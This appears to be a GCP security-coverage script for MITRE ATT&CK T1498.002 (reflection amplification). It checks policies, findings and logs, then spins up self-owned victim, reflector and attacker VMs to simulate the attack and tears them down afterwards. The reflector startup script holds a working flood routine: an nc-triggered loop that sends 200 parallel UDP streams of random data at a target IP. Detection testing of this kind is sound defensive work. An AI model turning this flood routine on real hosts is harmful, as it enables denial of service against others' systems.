#!/usr/bin/env bash
# Source common utilities if they exist
COMMON_SCRIPT="$(dirname "$0")/../common.sh"
if [ -f "${COMMON_SCRIPT}" ]; then
    source "${COMMON_SCRIPT}"
fi

# MITRE ATT&CK Mapping Script
# Technique: T1498.002 - Reflection Amplification
# Tactics: impact
# Platform: Google Cloud Platform (GCP)
# 
# Description:
# Adversaries may attempt to cause a denial of service (DoS) by reflecting a high-volume of network traffic to a target. 
# This type of Network DoS takes advantage of a third-party server intermediary that provides a much larger response 
# to a small request (amplification).
#
# In this simulation:
# 1. We create a Victim VM.
# 2. We create a Reflector VM.
# 3. We create an Attacker VM.
# 4. The Attacker sends a trigger to the Reflector.
# 5. The Reflector sends an "amplified" volume of traffic to the Victim.
# NOTE: Real-world reflection often uses IP spoofing, which is restricted in GCP VPCs. 
# This simulation demonstrates the flow and impact of reflected traffic.

# Project configuration
PROJECT_ID="${PROJECT_SECURE:-$(run_gcloud config get-value project)}"
ZONE="us-east1-b"
VICTIM_NAME="ttp-sim-t1498-002-victim-$(date +%s)"
REFLECTOR_NAME="ttp-sim-t1498-002-reflector-$(date +%s)"
ATTACKER_NAME="ttp-sim-t1498-002-attacker-$(date +%s)"
NETWORK="mitre-net-1782778551"
SUBNET="mitre-net-1782778551-subnet"

# Function fallback if common.sh is not available

echo "====================================================================="
echo "Evaluating GCP Coverage for T1498.002 (Reflection Amplification)..."
echo "Tactics: impact"
echo "Project ID: ${PROJECT_ID}"
echo "====================================================================="

# 1. Prevention / Organization Policies
echo "[*] Checking associated Organization Policies..."
# Check for policies that might restrict external IPs or certain network behaviors
run_gcloud org-policies describe constraints/compute.restrictExposedPorts --project "${PROJECT_ID}" || echo "Policy constraints/compute.restrictExposedPorts not found or error."

# 2. Detection / Security Command Center (SCC)
echo "[*] Querying Security Command Center for related findings..."
if [ -n "${ORG_ID}" ]; then
  run_gcloud scc findings list "${ORG_ID}" --location=global \
    --filter="state=\"ACTIVE\" AND category=\"DOS: NETWORK_REFLECTION_ATTACK\"" \
    --limit=5
else
  echo "ORG_ID not set, skipping SCC query."
fi

# 3. Telemetry / Cloud Audit Logs
echo "[*] Simulating Cloud Logging query for telemetry..."
run_gcloud logging read "logName=\"projects/${PROJECT_ID}/logs/cloudaudit.googleapis.com%2Factivity\" AND protoPayload.methodName=\"v1.compute.instances.insert\"" --limit=5 --project "${PROJECT_ID}"

echo ""
echo "====================================================================="
echo "ACTIVE SIMULATION: T1498.002 - Reflection Amplification"
echo "====================================================================="

# --- SETUP ---
echo "[*] SETUP: Creating Victim VM..."
run_gcloud compute instances create "${VICTIM_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --project "${PROJECT_ID}" \
    --network="${NETWORK}" \
    --subnet="${SUBNET}" \
    --shielded-secure-boot \
    --no-address --quiet || { echo "Failed to create victim instance. Exiting."; exit 1; }

VICTIM_IP=$(run_gcloud compute instances describe "${VICTIM_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}" --format="get(networkInterfaces[0].networkIP)")
echo "[*] SETUP: Victim Internal IP: ${VICTIM_IP}"

# Create a temporary startup script for the Reflector
# It will listen for a trigger on port 8888, then flood the victim.
# Use mktemp so concurrent runs cannot clobber each other's script.
REFLECTOR_STARTUP=$(mktemp /tmp/reflector_startup_t1498_002.XXXXXXXX.sh)
cat <<EOF > "${REFLECTOR_STARTUP}"
#! /bin/bash
apt-get update && apt-get install -y netcat-openbsd

# Listen for a trigger. When received, start a "reflection flood"
while true; do
  nc -l -p 8888 -c "echo 'Trigger received. Starting reflection...'; for i in {1..200}; do timeout 2s cat /dev/urandom | nc -u ${VICTIM_IP} 9999 & done"
done
EOF

echo "[*] SETUP: Creating Reflector VM..."
run_gcloud compute instances create "${REFLECTOR_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --project "${PROJECT_ID}" \
    --network="${NETWORK}" \
    --subnet="${SUBNET}" \
    --shielded-secure-boot \
    --metadata-from-file="startup-script=${REFLECTOR_STARTUP}" \
    --no-address --quiet || { echo "Failed to create reflector instance. Exiting."; exit 1; }

REFLECTOR_IP=$(run_gcloud compute instances describe "${REFLECTOR_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}" --format="get(networkInterfaces[0].networkIP)")
echo "[*] SETUP: Reflector Internal IP: ${REFLECTOR_IP}"

# Create a temporary startup script for the Attacker
# It will send the trigger to the reflector.
# Use mktemp so concurrent runs cannot clobber each other's script.
ATTACKER_STARTUP=$(mktemp /tmp/attacker_startup_t1498_002.XXXXXXXX.sh)
cat <<EOF > "${ATTACKER_STARTUP}"
#! /bin/bash
apt-get update && apt-get install -y netcat-openbsd
sleep 30 # Wait for reflector to be ready
echo "TRIGGER" | nc ${REFLECTOR_IP} 8888
EOF

echo "[*] SETUP: Creating Attacker VM..."
run_gcloud compute instances create "${ATTACKER_NAME}" \
    --zone="${ZONE}" \
    --machine-type="e2-micro" \
    --project "${PROJECT_ID}" \
    --network="${NETWORK}" \
    --subnet="${SUBNET}" \
    --shielded-secure-boot \
    --metadata-from-file="startup-script=${ATTACKER_STARTUP}" \
    --no-address --quiet || { echo "Failed to create attacker instance. Exiting."; exit 1; }

# --- EXECUTION ---
echo "[*] EXECUTION: Triggering reflection from attacker to reflector..."

# --- VALIDATION ---
echo "[*] VALIDATION: Verifying simulation intent and telemetry..."
echo "Waiting 120 seconds for instances to start and run reflection..."
sleep 120

# Check for network traffic in VPC Flow Logs
echo "Checking for reflected traffic in VPC Flow Logs (Reflector -> Victim)..."
run_gcloud logging read "resource.type=\"gce_subnetwork\" AND jsonPayload.connection.src_ip=\"${REFLECTOR_IP}\" AND jsonPayload.connection.dest_ip=\"${VICTIM_IP}\"" \
    --project "${PROJECT_ID}" --limit 10 --format="table(timestamp, jsonPayload.connection.src_ip, jsonPayload.connection.dest_ip, jsonPayload.bytes_sent)"

# --- TEARDOWN ---
echo "[*] TEARDOWN: Removing temporary instances..."
run_gcloud compute instances delete "${ATTACKER_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}"
run_gcloud compute instances delete "${REFLECTOR_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}"
run_gcloud compute instances delete "${VICTIM_NAME}" --zone="${ZONE}" --project "${PROJECT_ID}"
rm -f "${REFLECTOR_STARTUP}"
rm -f "${ATTACKER_STARTUP}"

echo ""
echo "[+] T1498.002 Simulation and Coverage mapping complete."
